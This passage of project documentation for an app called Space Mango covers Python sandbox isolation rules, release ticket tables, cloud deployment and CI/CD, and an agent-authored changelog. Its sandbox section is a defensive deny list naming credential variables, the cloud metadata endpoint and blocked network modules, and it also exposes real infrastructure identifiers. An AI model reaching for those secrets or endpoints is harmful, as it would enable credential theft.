| **Typed Block Outputs & Proposed Write Diffs** | Output Validator (`runtime-boundary.js`) | Validated against `@space-mango/spec` `blockRegistry` (`<= 1 MiB`); executable HTML/JS rejected | Promoted via immutable Space revision; writes bound to exact `artifactVersion` + `diffHash` approval |

##### 3. Locked Execution Ceilings & Isolation Invariants
1. **Zero Host Secrets / Zero Direct DB Access:** Sandbox environment is scrubbed (`env: { PYTHONNOUSERSITE: '1', PYTHONDONTWRITEBYTECODE: '1', HOME: tmpDir, SPACE_MANGO_SANDBOX: '1' }`). Zero `DATABASE_URL`, `FIREBASE_*`, `OPENROUTER_*`, or cloud metadata tokens ever enter the sandbox.
2. **Deny-All Network Default:** Outbound sockets, HTTP/HTTPS, DNS, and metadata endpoints (`169.254.169.254`) are denied by default (both OS/container network namespace deny and Python startup site-guard blocking `socket.socket`, `urllib`, `http.client`). Any future external network capability requires a separately reviewed ADR and explicit user grant.
3. **Hard Resource Ceilings (Per Run):**
   - **CPU:** `1 vCPU`
   - **Memory:** `2 GiB` (local CI guard configurable up to `2 GiB`)
   - **Wall-Clock Duration:** `60 seconds` max (hard SIGKILL on timeout)
   - **Ephemeral Scratch Disk:** `256 MiB` max (destroyed unconditionally on exit/error/cancel)
   - **Input Snapshot Cap:** `5 MiB` (`5,242,880` bytes)
   - **Output Payload Cap:** `1 MiB` (`1,048,576` bytes)
   - **Sandbox Tool Calls (V1):** `0` (pure snapshot-in → typed-output-out; no live broker or direct record writes)
4. **Concurrency, Quotas & Restart-Safe Cancellation:**
   - Quota reservation is atomic/concurrency-safe per Space (default max `2` concurrent runs, `50` runs/day per Space).
   - Validated run state machine: `queued → running → succeeded | failed | cancelled | timed_out` (terminal states are immutable; duplicate dispatch/cancel calls are idempotent).
   - Cancellation persists `cancel_requested_at` in Cloud SQL so cancellation survives dispatcher restart and terminates the addressed sandbox unconditionally.
5. **Fail-Closed Policy:** Boot failure, missing sandbox binary, timeout, invalid state transition, quota breach, oversized/malformed output, or cleanup failure MUST fail closed into a durable `failed` or `timed_out` audit receipt — **never** falling back to unsandboxed host execution.
6. **Typed Output & Exact-Diff Approval Boundary:**
   - Outputs must validate against `@space-mango/spec` `SpaceBlockSchema`; unknown block types, `<script>`/executable HTML/JS, invalid entity/field refs, or stale `baseRevisionId` are rejected.
   - Any proposed record mutation is emitted as a declarative write-diff bound to `SHA-256(spaceId + artifactId + version + canonicalDiffJson)`. Changing the artifact version or diff invalidates any prior approval; replay of a consumed approval token is rejected (`409`).
7. **Consumer Boundary:** End-user Space views, shared `/s/:token` views, and Member/Viewer roles NEVER receive artifact source, snapshots, raw stdout/stderr logs, or execution controls.

##### 4. Follow-On Ticket Ownership & Gates (`#17`–`#21`)
- **`#17` (Persistence):** `src/db/schema.ts` (`space_runtime_artifacts`, `space_runtime_runs`) + `apps/fluid-workspace/modules/v3/store/runtime.js` + unit/security tests.
- **`#18` (Sandbox Adapter):** `apps/fluid-workspace/modules/v3/runtime-sandbox.js` + isolation/timeout/egress/cancel tests.
- **`#19` (Input/Output Approval Boundary):** `apps/fluid-workspace/modules/v3/runtime-boundary.js` + schema/diff-hash/replay tests.
- **`#20` (Nebula & Builder Authoring UI):** Owner/Editor-only authoring drawer + durable run progress + typed block preview + versioned promotion (`apps/space-mango-web/src/features/v3-desk/desk/PythonFeatureDrawer.tsx`).
- **`#21` (Threat-Probe Verification Suite):** `apps/fluid-workspace/test/python-runtime-security.test.js` proving all 10 threat probes fail closed, clearly distinguishing local sandbox tests from deployed Cloud Run Jobs verification.

### 7.8 Space Mango V5.2 Fast `<20s` Core App Builder, Actionable Blocks, Formulas, Live Connectors & Viral Remix (`FB-01`–`FB-05a`) `[IMPLEMENTED]`

| Ticket | Scope & Deliverables | Key Owned Files | Status |
|---|---|---|---|
| **`FB-01`** | **Spec Primitives**: Zero-eval recursive-descent `formula.ts` (`validateFormulaSyntax`, `evaluateFormula`), `SpaceFieldDefinition.formula`, 5-kind `SpaceActionStep`, `SpaceQueryConnectorSource`, `generatePrunedBlockCatalog` (`<= 2,400` chars), and `CompactBlueprintSchema` + `expandCompactBlueprint` + `summarizeSpaceOutline` (`<= 1,200` chars). | `packages/space-spec/src/{formula.ts,compact-blueprint.ts,block-registry.ts,space-document.ts,index.ts}` | `DONE` |
| **`FB-02`** | **Fast `<20s` Core App Builder & 3-Zone Intent Gate**: `classifyChatBuildIntent` (`<1ms` Zone 0 disqualifiers, `reuse_existing` & `explicit_evolve`, Zone 1 `explicit_build`, `<=250ms` `<=150`-token Hydrogen Zone 2 + `"Shape into a Space"` `action_card`), `recallUnifiedContext` (`<= 800` chars), two-stage `synthesizeSpaceFast` with 1-shot Zod repair, recursive `children[]` normalization, and Petri `layout_init` → `block_patch` SSE streaming. | `apps/fluid-workspace/modules/v3/{intent-gate.js,builder.js,nebula-orchestrator.js,subagent-runtime.js}` | `DONE` |
| **`FB-03`** | **Actionable Blocks, Formula Evaluation & `$0`-Token Action Runner**: `executeDeterministicAction` (`set_fields`, `increment_field`, `create_record`, `navigate_card`, `sync_connector`), DB-persistent `ChecklistBlock`, 1-tap `QuickLogBlock` presets, `ChartBlock` `aggregate` + `dateBucket`, and `KanbanBoardBlock` drag-and-drop + inline `+ Add`. | `apps/space-mango-web/src/features/v3-desk/{desk/actionRunner.ts,blocks/checklist/index.tsx,blocks/quick-log/index.tsx,blocks/chart/index.tsx,blocks/kanban/index.tsx}` | `DONE` |
| **`FB-04`** | **Unified 13 OAuth Connector Dispatch & Full `v4.0` Viral Remix**: `execQueryConnector` (13 adapters, `applyFieldMap`, `capOutputTo4KiB`), `$0`-token `POST /api/v3/spaces/:spaceId/queries/:queryId/sync` (3s SLA + `STATE_DELTA`), `ReadOnlyConnectorRunner` Petri wiring (`router-petri.js`), `remixFromShareToken` preserving `docs`/`actions`/`aiTasks`/`version: '4.0'` + `includeStarterRecords`, populated `/s/:token` previews, non-revoking share links, and `editor`/`member`/`viewer` card ACLs in `ShareSheet.tsx`. | `apps/fluid-workspace/modules/{v3/tools/query-connector.js,v3/router.js,v3/store/space-sharing.js,petri-runtime/router-petri.js}`, `apps/space-mango-web/src/features/v3-desk/desk/ShareSheet.tsx` | `DONE` |
| **`FB-05a`** | **Master Documentation & README Consolidation (`v5.2.0`)**: Consolidated §§3, 4, 5, 7, 9 of `MASTER_DOCUMENTATION.md` and `README.md` with exact `v5.2.0` contracts and interfaces. | `MASTER_DOCUMENTATION.md`, `README.md` | `DONE` |

### 7.9 Space Mango V5.3 Automated CI/CD, 100k Scale & Auto-Ontology (`OPS-01`–`OPS-02`, `SC-01`–`SC-02`, `ONT-01`–`ONT-03`) `[IMPLEMENTED]`

| Ticket | Scope & Deliverables | Key Owned Files | Status |
|---|---|---|---|
| **`OPS-01`** | **Automated Git-to-Cloud-Run Production CI/CD**: Multi-workspace `Dockerfile`, `cloudrun-worker.yaml`, `scripts/migrate-production.mjs` (`pg_advisory_lock` + SHA-256 `schema_migrations`), `scripts/setup-gcp-wif.sh`, and `.github/workflows/deploy-production.yml` (verify job, keyless WIF auth, Cloud SQL Auth Proxy migrations, worker + canary `--no-traffic` `/api/health` + auto-rollback). | `.github/workflows/deploy-production.yml`, `Dockerfile`, `cloudrun-worker.yaml`, `scripts/{migrate-production.mjs,setup-gcp-wif.sh}`, `package.json` | `DONE` |
| **`OPS-02`** | **Codex CLI Harness Dispatch & Read-Only Review Wrappers**: `scripts/codex-dispatch.mjs` (`npm run codex:dispatch`) for isolated `/tmp/sm-worktrees/<ticket>` execution and `scripts/codex-review.mjs` (`npm run codex:review`) for read-only Principal Architect branch reviews. | `scripts/{codex-dispatch.mjs,codex-review.mjs}`, `package.json` | `DONE` |
| **`SC-01`** | **100k SSE, ACL, Pool & Asset Cache Hardening**: 1-row ACL SQL + generation-fenced LRU `aclCache`, SSE `'drain'` backpressure (`router-petri.js`), singleton/bounded pool + standalone `LISTEN` client + 1-RPC `consume_rate_limit_token` (`ephemeral-store.js`, `subagent-runtime.js`, `pg-fanout.js`), cross-instance `setTurnCancelFlag` (`nebula-orchestrator.js`), and immutable `/assets/*` headers (`server.js`). | `apps/fluid-workspace/{server.js,modules/petri-runtime/{router-petri.js,pg-fanout.js},modules/v3/{ephemeral-store.js,subagent-runtime.js,nebula-orchestrator.js}}` | `DONE` |
| **`SC-02`** | **100k Data Path, Retention & Fanout Seam**: `O(1)` record writes (`loadDependencyRecords` 2000-row guard) + keyset cursor pagination (`records.js`), bounded `getSpaceDetail` (`spaces-pg.js`), 7-day `pruneOldSpaceEvents` sweeper (`store-adapter.js`, `worker.js`), and sharded `EventFanoutProvider` seam (`createEventFanout` in `pg-fanout.js`). | `apps/fluid-workspace/{worker.js,modules/v3/store/{records.js,spaces-pg.js},modules/petri-runtime/{pg-fanout.js,store-adapter.js}}` | `DONE` |
| **`ONT-01`** | **Zero-Touch Lite Ontology Package**: `@space-mango/lite-ontology` (`165`-line `engine.ts`, `contracts.ts`, `profiler.ts` with Jaccard overlap, abbreviation/LLM auto-drafter, behavioral boost, `checkAnswerable`, OSI YAML/JSON export/import). | `packages/lite-ontology/src/{contracts.ts,engine.ts,profiler.ts,index.ts}`, `tests/v53-lite-ontology.test.js` | `DONE` |
| **`ONT-02`** | **Auto-Ontology Runtime, DB Schema & Enterprise OSI Import**: `auto-ontology.js`, `202612030001_v53_lite_ontology.sql` (`ontology_links`, `ontology_actions`, `schema_migrations`), Drizzle schema parity, background hooks + ReBAC filtering + `/api/v3/spaces/:spaceId/semantic/check-answerable` & `/api/v3/semantic/import-osi`. | `apps/fluid-workspace/modules/ontology-runtime/auto-ontology.js`, `apps/fluid-workspace/modules/{v3/router.js,v3/nebula-orchestrator.js,v3/subagent-runtime.js}`, `src/db/schema.ts`, `supabase/migrations/202612030001_*.sql` | `DONE` |
| **`ONT-03`** | **Joint Multi-Agent Harness Strategy & `v5.3.0` Consolidation**: Recorded Codex CLI + Antigravity model routing & bidirectional quota-failover rules in `AGENTS.md` and consolidated `v5.3.0` across `MASTER_DOCUMENTATION.md` and `README.md`. | `AGENTS.md`, `MASTER_DOCUMENTATION.md`, `README.md` | `DONE` |

## 8. Infrastructure, Deployment & Mandatory Verification Gate

- **Frontend (`apps/space-mango-web`)**: Vite + React 19.3.1 + Tailwind v4 + shadcn/ui + `@tiptap/react` + `@tanstack/react-table` + `recharts` + `@supabase/supabase-js` + in-house `NebulaMessageBlocks` & `BlockRenderer` on Vercel CDN (`npm run build` stages `/brand/*`, all 22 `/assets/agent-icons/*.svg`, and all 100 `/assets/app-icons/*.svg`).
- **API Gateway (`apps/fluid-workspace` / `api/index.js`)**: Node.js `>=22` (for `@ai-sdk/code-mode` QuickJS) on Vercel Functions (`space-mango/space-mango-workspace`, `https://space-mango-workspace.vercel.app`) with Fluid Compute (`waitUntil` background Sub-Agents) and **Supavisor Transaction Pooler (`:6543`)**.
- **Database, Auth, Memory & Realtime**: Single managed Supabase project `space mango` (`ref: hnhjvqawapvethogmndl`, Postgres 17.11, `ap-south-1`).
- **Model Provider**: OpenRouter (`FLUID_OPENROUTER_API_KEY` encrypted secret; default `FLUID_AGENT_MODEL = nvidia/nemotron-3.5-super-vl:free`).
- **V4.0 Routing, Migration & Security Infrastructure Notes (`[IMPLEMENTED]`)**:
  - Updated `vercel.json` with SPA rewrite for `/popout/:spaceId/:cardId` → `/index.html` and clean static serving headers for `/manifest.webmanifest` and `/sw.js`, allowing isolated `srcdoc` iframes inside the same origin app shell (`sandbox="allow-scripts"` enforces zero host DOM/storage access).
  - Applied non-destructive migration `supabase/migrations/202611250004_v4_hybrid_widgets_and_chat_blocks.sql` to live Supabase project `hnhjvqawapvethogmndl` (`20 → 23` tables verified with RLS).
- **Mandatory 5-Step Pre-Commit & Pre-Deploy Verification Gate** *(steps 1–4 verified locally & against live Supabase schema; step 5 live Vercel production deploy & endpoint verification completed on `https://space-mango-workspace.vercel.app`)*:
  1. `npm test` — Root SDK + `src/v3` `AppSpec v3.5` / `v4.0` & `AppSpecDiff` tests (0 failures), including all 12+ field types, 19 Tier-A blocks, layout preservation, and `widget-synthesizer` static security rejection checks.
  2. `node --test apps/fluid-workspace/test/v3-router.test.js apps/fluid-workspace/test/v4-features.test.js` — Exact frontend-to-backend E2E contract suite including V4 multi-turn typo + `"yes"` confirmation + button `decisions`, Turn Stop, Poll CRUD/voting, Move/Copy Card, Home Pins, `MessageChannel` widget action ACL checks, non-blocking async Sub-Agent dispatch, Living Docs, `@ai-sdk/code-mode`, Temporal Hybrid Memory, Approval AST, and Share/Remix.
  3. Live Supabase Postgres migration & table/column verification (`hnhjvqawapvethogmndl`, covering all 23 tables including `home_pins`, `space_polls`, and `space_poll_votes`).
  4. `npm --prefix apps/space-mango-web run build` — Strict TypeScript + Vite bundle + asset verification (`/brand/space-mango-orbit.png`, 21 `agent-icons/*.svg`, 100 `app-icons/*.svg`, and V4 PWA `manifest.webmanifest` / `sw.js`).
  5. Live Vercel production deployment & HTTP endpoint verification (`https://space-mango-workspace.vercel.app`: `/`, `/api/health`, `/manifest.webmanifest`, `/sw.js`, `/popout/:spaceId/:cardId`).
  6. **Mandatory Live Browser QA + Supabase DB/Logs Audit + Indestructible Log (`AGENTS.md` Zero-Bypass Gate):** Run parallel `browser` subagent (0 console errors, 0 failed asset/network requests, interactive UI & Nebula Chat check, screenshots staged in `docs/assets/qa/`) + `supabase_mcp` DB/Logs audit subagent (migrations, 100% RLS, 0 SQL errors/5xx in 24h logs). Fix & re-verify any live bug before closing, and append a permanent entry with screenshots to `QA_VERIFICATION_LOG.md`.

### 8.1 Cloud Run + Cloud SQL PostgreSQL Deployment Truth & Supabase Migration Parity (`PK-00`–`PK-03`) `[IMPLEMENTED]`

- **Cloud Run Service Manifest (`cloudrun-service.yaml`)**:
  - Knative Service `space-mango` (`containerPort: 3000`, `NODE_ENV=production`, `HOST=0.0.0.0`, `cpu: "2"`, `memory: 1Gi`, `run.googleapis.com/cpu-throttling: "false"`).
  - **Long-Lived SSE & High-Density Concurrency**: `timeoutSeconds: 3600` (60-minute SSE stream ceiling) and `containerConcurrency: 500`, with `autoscaling.knative.dev/minScale: "0"` / `maxScale: "10"` and `/api/health` startup (`initialDelaySeconds: 3`, `periodSeconds: 5`, `failureThreshold: 12`) + liveness (`periodSeconds: 30`, `timeoutSeconds: 5`) probes.
  - **Cloud SQL PostgreSQL Binding**: Connects over Cloud SQL Unix socket (`run.googleapis.com/cloudsql-instances: "project-a0b33490-bcce-4ead-9ac:asia-southeast1:ai-studio-77e10a3d"`, `SQL_HOST=/cloudsql/...`, `SQL_DB_NAME=app_db`, `SQL_USER=app_user`), with `SQL_PASSWORD` (`space-mango-sql-password`) and `OPENROUTER_API_KEY` (`space-mango-openrouter-key`) injected from Secret Manager.
- **Single-Connection `PgNotifyFanout` (`apps/fluid-workspace/modules/petri-runtime/pg-fanout.js`)**:
  - Maintains **at most 1 dedicated `pool.connect()` DB client** per Cloud Run instance executing `LISTEN "space_events"`, fanning out wakeups in-process via `EventEmitter` (`space:<spaceId>` and `*`) to up to `500` concurrent SSE subscribers (preventing connection pool exhaustion), with exponential-backoff reconnect (`500ms` base up to `30s`) and immediate `publishLocal` notification.
- **Standalone Petri & Nebula Worker (`npm run worker` → `apps/fluid-workspace/worker.js`)**:
  - Runs `startNebulaWorkerLoop` + `startPetriWorkerLoop` against Cloud SQL `petri_transitions` across `['interactive', 'build', 'compute_paid', 'ontology_paid']`, woken by `PgNotifyFanout` plus 1s poll/sweep timers (`PETRI_WORKER_POLL_MS`, `PETRI_WORKER_SWEEP_MS`).
- **Cloud SQL ↔ Supabase Migration Parity**:
  - `src/db/schema.ts` (Drizzle ORM) and `supabase/migrations/` (`202611100001_*` .. `202612030001_*`) remain 1:1 synchronized across all 53 `public` tables (plus `public.schema_migrations`), `CHECK` constraints, `notify_space_event()` trigger, and RLS policies.

### 8.2 Automated Git-to-Cloud-Run Production CI/CD & Codex Harness Scripts (`OPS-01` & `OPS-02`) `[IMPLEMENTED]`

- **GitHub Actions Pipeline (`.github/workflows/deploy-production.yml`)**:
  - **Job 1 (`verify`)**: Runs `npm ci`, `npm run build`, `npm test`, v5.1/v5.2 suites (`tests/v52-spec-primitives.test.js`, `petri-kernel-v0-adversarial.test.js`, `v52-fast-builder.test.js`, `v52-connectors-and-remix.test.js`), `node scripts/run-evals.js --mode=offline`, and `node scripts/check-bundle-budget.js`.
  - **Job 2 (`deploy`, `needs: verify`)**: Authenticates via **keyless GCP Workload Identity Federation** (`google-github-actions/auth@v2`, provisioned with `scripts/setup-gcp-wif.sh`), starts `cloud-sql-proxy v2.14.1`, runs `node scripts/migrate-production.mjs` (`npm run db:migrate`, acquiring `pg_advisory_lock(84729104)` and verifying SHA-256 checksums in `public.schema_migrations`), builds & pushes the multi-workspace `Dockerfile` (`node:22-slim` builder + non-root `node` runner) to Artifact Registry, deploys `space-mango-worker` (`cloudrun-worker.yaml`: `concurrency: 1`, `min: 1`, `max: 10`), deploys `space-mango` as a **`--no-traffic` canary** (`concurrency: 200`, `max: 50`, `timeout: 3600`), polls `$canary_url/api/health` (`10 × 10s`), and either promotes the canary tag to `100%` or automatically rolls traffic back to the prior ready revision on failure.
- **Codex CLI Harness Wrappers (`OPS-02`)**:
  - `npm run codex:dispatch` (`scripts/codex-dispatch.mjs`): Provisions isolated `/tmp/sm-worktrees/<ticket>` branches, symlinks `node_modules` temporarily during `codex exec` (removing the symlink in `finally` before commits), and writes structured reports.
  - `npm run codex:review` (`scripts/codex-review.mjs`): Executes read-only (`-s read-only`) Principal Architect branch diffs against Locked ADRs, returning `APPROVED` or `CHANGES_REQUESTED`.

---

## 9. Change Log with Version History

> **APPEND-ONLY IMMUTABLE LOG GOVERNANCE:** Once locked, entries in this section are **permanent and non-changeable**. Historical entries must **never** be removed, altered, or rewritten. Every new architectural decision, pivot, fix, or release MUST be appended as a new top row with version, date, author, and learnings/superseding references.

| Version | Date | Author / Agent | Changes & Milestones |
|---|---|---|---|
| `5.3.3` | 2026-12-03 | Antigravity Carbon | **Auto-Ontology Live Precision & Full V5 `nebula-core` Wiring:** Verified live zero-touch Auto-Ontology on `http://127.0.0.1:3000` and fixed 3 subtle live-data edge cases: (1) stripped structural ID prefixes (`fld_`, `ent_`, `qry_`, `act_`, `crd_`, `spc_`, `doc_`) and stopwords in `packages/lite-ontology/src/profiler.ts` so `fld_*` columns no longer false-match on `"fld"` and Jaccard value-overlap (`inferred_value_join`, `confidence: 0.96`) fires strictly between semantically/empirically matching columns; (2) expanded entity-level `conceptIds` to their member field concepts in `packages/lite-ontology/src/engine.ts` (`findJoinPaths`) and included `space.field->space.field(relation)` in `compactSubgraphPrompt`; (3) wired V5 `nebula-core/worker-loop.js` and `nebula-core/coordinator.js` into `getOrCreateAutoOntology` (preserving dual-grant `accessibleSpaceIds` filtering and `seedRecords` snapshots). Verified `103/103` `npm test`, `20/20` v5 + ontology E2E suites, and live 2-Space Jaccard join discovery (`spc_groceries.fld_dept -> spc_meals.fld_aisle`). |
| `5.3.2` | 2026-12-03 | Antigravity Carbon | **Creative, Domain-Bespoke App Synthesis & Forgiving `CompactBlueprint` Auto-Healer:** Diagnosed and eliminated the 4 root causes that flattened LLM-built Spaces into generic `metric-row + table` clones: (1) hardened `CompactBlueprintSchema` and `expandCompactBlueprint` (`packages/space-spec/src/compact-blueprint.ts`) to accept field/block type aliases, 3-element option/currency tuples, 2-argument container-children tuples (`["stack", [...]]` and `props.children`), string `checklist` items, auto-created missing `queries`/`docs`, and `ALLOWED_PROPS_BY_BLOCK` stripping so `z.strictObject` never rejects creative LLM cards; (2) upgraded `normalizeSynthesizedDocument`, `normalizeFieldsMap`, and `normalizeSingleBlock` (`apps/fluid-workspace/modules/v3/builder.js`) to preserve `CompactBlueprint` tuple fields and `card.blocks` (and prune empty top-level containers) instead of falling through to `enrichEntityWorkspace`; (3) expanded `selectBlocksForPrompt` fallback diversity (`packages/space-spec/src/block-registry.ts`), added 6 domain capability bundles (`travel_itinerary`, `finance_budget`, `wellness_nutrition`, `event_planning`, `project_execution`, `curation_library`) in `intent-block-router.js`, and upgraded `buildFastStageASystemPrompt` (`maxBlocks: 16`, creative multi-card rules, `maxTokens: 2600`, `temperature: 0.45`) plus multi-card `buildNeutralBlankSlate`. Verified `103/103` root tests, `9/9` `v52-fast-builder` tests, `3/3` `block-routing` (140 cases), `97/97` offline evals, `153.09 KB <= 220 KB` gzip budget, and 3 distinct live Chromium builds (`v532_kyoto_desk.png`, `v532_fitness_desk.png`, `v532_books_desk.png`). |
| `5.3.1` | 2026-12-03 | Antigravity Neon | **Legacy V2 UI Removal + Live Desk/Builder Quality Fixes:** Removed the dead legacy V2 frontend bundle (`apps/space-mango-web/src/features/task-workspace/`, legacy `?v2=1` routing in `App.tsx`, and legacy V2-only `app-themes.test.js`/`frontend-loading.test.js`), relocating `HostApiError` & `hostRequest` into `src/auth/client.ts` (reducing initial authenticated Desk JS from `155.35 KB` → **`153.09 KB` gzip**, `69.6%` of `220 KB` budget). Fixed 5 live Desk & fallback-builder bugs uncovered in local Chromium QA: (1) increased `InfiniteCanvas.tsx` card spacing (`CARD_GAP_Y = 680`, `CARD_GAP_X = 580`) to eliminate vertical Row 1/Row 2 overlap; (2) sized `.v3-infinite-canvas` to `calc(100vh - 220px)`, shifted `.v3-nebula-dock` when Chat is open on desktop, and prevented `.v3-table-controls` `CSV` button wrapping in `v3-desk.css`; (3) added `parseInlineMarkdownToProseMirror` in `LivingDocCard.tsx` so `**bold**`, `*italic*`, and `` `code` `` render as rich ProseMirror marks instead of raw asterisks; (4) broadened `classifyUserIntent` structural-addition matching in `coordinator.js` so `"Add a budget tracker card"` routes to `edit`/`upgrade_space_structure` instead of `add_record`; (5) hardened `normalizeFieldsMap` and `buildStarterRowsForEntity` in `builder.js` to eliminate `field_1`..`field_6` raw headers and repetitive placeholder rows. Verified `103/103` root tests, `15/15` v5 tests (+2 new regression tests), `97/97` offline evals, `153.09 KB` gzip bundle budget, and live headless Chromium screenshot (`docs/assets/qa/v531_clean_desk_qa.png`). |
| `5.3.0` | 2026-12-03 | Antigravity Carbon + Codex Swarm (`OPS-01`, `OPS-02`, `SC-01`, `SC-02`, `ONT-01`–`ONT-03`) | **Automated Git-to-Cloud-Run CI/CD, `100`→`100,000+` Scalability Hardening, Universal Zero-Touch Auto-Ontology & Joint Multi-Agent Harness (`OPS-01`–`OPS-02`, `SC-01`–`SC-02`, `ONT-01`–`ONT-03`):** (1) **Production CI/CD & Codex Wrappers (`OPS-01`, `OPS-02`)**: Shipped `.github/workflows/deploy-production.yml` (keyless WIF, Cloud SQL Auth Proxy + `scripts/migrate-production.mjs` with `pg_advisory_lock` + SHA-256 `schema_migrations`, multi-workspace `Dockerfile`, `cloudrun-worker.yaml`, canary `--no-traffic` `/api/health` + automatic rollback) and `scripts/codex-dispatch.mjs` / `scripts/codex-review.mjs` (§8.2); (2) **`100`→`100,000+` Concurrent User Scale (`SC-01`, `SC-02`)**: Eliminated `6× getSpaceDetail()` SSE amplification via 1-row ACL SQL + generation-fenced LRU `aclCache`, added SSE `'drain'` backpressure (`router-petri.js`), unified Cloud SQL pool + standalone `LISTEN` client + 1-RPC `consume_rate_limit_token` (`ephemeral-store.js`, `pg-fanout.js`), added cross-instance `setTurnCancelFlag`, set `immutable` cache headers strictly on hashed `/assets/*` (`server.js`), bounded record dependency checks (`O(1)` writes) + keyset cursor pagination (`records.js`/`spaces-pg.js`), added 7-day `pruneOldSpaceEvents` sweeper (`worker.js`), and introduced sharded `EventFanoutProvider` seam (`createEventFanout` in `pg-fanout.js`) (§5.10); (3) **Universal Zero-Touch Auto-Ontology (`ONT-01`, `ONT-02`)**: Shipped `@space-mango/lite-ontology` (`165`-line `engine.ts` + `profiler.ts` + `contracts.ts`) and `modules/ontology-runtime/auto-ontology.js` at `$0` GPU cost with automatic background profiling on Space builds/record writes/connector syncs, Jaccard value-overlap cross-Space join discovery, cryptic abbreviation + optional LLM semantic auto-drafter, `draft -> validated -> certified` metric conflict lifecycle, `checkAnswerable` anti-hallucination gate + `<= 800`-char pruned subgraphs, ReBAC + `nebula_context_grants` filtering, `202612030001_v53_lite_ontology.sql` (`53` `public` tables + `schema_migrations`), and enterprise-gated OSI YAML/JSON `POST /api/v3/semantic/import-osi` (§3, §4.8, §5.10, §6.6); (4) **Joint Harness Strategy (`ONT-03`)**: Recorded Codex CLI (`gpt-6-luna` / `gpt-6-sol` / `gpt-6-astra`) + Antigravity (`Carbon` / `Neon`) routing, bidirectional quota failover, and `$0` OpenRouter Free isolation in `AGENTS.md` and consolidated `MASTER_DOCUMENTATION.md` + `README.md` (§7.9, §9). |
| `5.2.0` | 2026-12-02 | Antigravity Agent (`FB-05a`) | **Fast `<20s` Core App Builder, Actionable Blocks, Formulas, Live Connectors & Viral Remix (`FB-01`–`FB-05`):** Consolidated `v5.2.0` across §§3, 4, 5, 7, and 9: (1) **Spec Primitives (`FB-01`)**: documented zero-eval recursive-descent `formula.ts` (`validateFormulaSyntax`, `evaluateFormula`, `SpaceFieldDefinition.formula`), 5-kind `SpaceActionStep`, `SpaceQueryConnectorSource`, `generatePrunedBlockCatalog` (`<= 2,400` chars, `>70%` catalog reduction), and `CompactBlueprintSchema` + `expandCompactBlueprint` + `summarizeSpaceOutline` (`<= 1,200` chars = `-80%` edit tokens) in `@space-mango/spec`; (2) **3-Zone Intent Gate & Two-Stage Builder (`FB-02`)**: documented `classifyChatBuildIntent` (`intent-gate.js`: `<1ms` Zone 0 disqualifiers, `reuse_existing` & `explicit_evolve`, `<1ms` Zone 1 `explicit_build`, `<=250ms` `<=150`-token Hydrogen Zone 2 + 1-click `"Shape into a Space"` `action_card`), `recallUnifiedContext` (`<= 800` chars bi-temporal + dual-grant memory injection), two-stage `synthesizeSpaceFast` (`ui_compile` + `data_hydrate`) with 1-shot Zod repair, recursive `children[]` container normalization, and Petri `layout_init` → `block_patch` SSE streaming; (3) **Actionable Blocks & `$0`-Token Action Runner (`FB-03`)**: documented `executeDeterministicAction` (`actionRunner.ts`), DB-persistent `ChecklistBlock`, 1-tap `QuickLogBlock` presets, `ChartBlock` `aggregate` (`sum`/`count`/`avg`/`min`/`max`) + `dateBucket` (`none`/`day`/`week`/`month`), and `KanbanBoardBlock` HTML5 drag-and-drop + inline `+ Add`; (4) **Unified 13 OAuth Connectors & Full `v4.0` Viral Remix (`FB-04`)**: documented `execQueryConnector` (`query-connector.js`: 13 adapters, `applyFieldMap`, `capOutputTo4KiB`), `$0`-LLM `POST /api/v3/spaces/:spaceId/queries/:queryId/sync` (3s SLA + `STATE_DELTA`), `ReadOnlyConnectorRunner` 3s SLA wiring (`router-petri.js`), `remixFromShareToken` preserving `docs`/`actions`/`aiTasks`/`version: '4.0'` + optional `includeStarterRecords`, populated `/s/:token` previews (`resolveShareToken`), non-revoking share links (`revokeExisting = false` default), and `editor`/`member`/`viewer` card ACLs in `ShareSheet.tsx`. |
| `5.1.0` | 2026-12-02 | Antigravity Agent (`PK-05a`) | **Unified Lite Petri Net Kernel & Paid Enterprise Spine (`PK-00`–`PK-05`):** Reconciled Cloud Run (`cloudrun-service.yaml`: `timeoutSeconds: 3600`, `containerConcurrency: 500`) + Cloud SQL PostgreSQL deployment alongside `supabase/migrations/` parity (§2.6, §8.1); documented `PK-00` 20-table schema reconciliation + 3 dead table drops (`202612020000_v50_reconcile_drift_and_drop_dead_tables.sql`) and `PK-01` 6 new `public` tables (`space_blocks`, `petri_transitions`, `space_event_log` + `notify_space_event()` trigger, `asset_catalog`, `board_lineage`, `tenant_entitlements`, plus `nebula_usage_ledger` compute/GPU columns in `202612020001_v51_petri_kernel.sql`, totaling 51 `public` tables in `src/db/schema.ts`) (§6.5); documented `@space-mango/petri-kernel` (`193`-line `scheduler.ts`, 5 Agentic Lanes, `L0_Dispatch`, `ContextDiscovery` gate, parallel `SPACE_BUILD` join, 3s connector SLA, `<= 16 KiB` pointer-only token rule) (§3, §4.6); documented `GET /api/v3/spaces/:spaceId/stream` (`STATE_SNAPSHOT`, `after_seq`/`Last-Event-ID`, mid-stream `ACCESS_REVOKED`, single-connection `PgNotifyFanout` `LISTEN space_events`), `POST /api/v3/spaces/:spaceId/command` (`ui_mutation` CAS, `confirm_operation`, `dispatch_utterance`), the 4 Future-Tier Seams (`OntologyProvider` → Stage 3 Paid **NVIDIA Auto Ontology**, `ComputeRunner` → Stage 2 Paid **Serverless Agent Notebooks** via gVisor + DuckDB/Polars, `AuthzProvider` → OpenFGA, `EntitlementGate`), and flags (`PETRI_KERNEL_V1_ENABLED`, `ALLOW_LOCAL_PYTHON_SANDBOX`) (§3.1, §5.8, §7.2). |
| `4.1.1-planning` | 2026-11-30 | Codex | **Consumer Launch P0 & AI Studio Handoff:** Added §7.7/#32 consumer launch gates, captured all 28 currently open GitHub issues and their acceptance criteria in `docs/AI_STUDIO_SCOPE_HANDOFF.md`, and linked the handoff and execution process from README. This is a dated snapshot; GitHub is the live issue-status record. No product runtime behavior changed. |
| `4.1-card-layout-draft` | 2026-11-28 | Codex | Desk Card grids use the available stage width, including when Chat is open. Card headers, table controls and Living Doc headers wrap in narrow Cards. The Card switcher follows the content in the Card footer. See §1.7.E for the Card and view identity trace. |
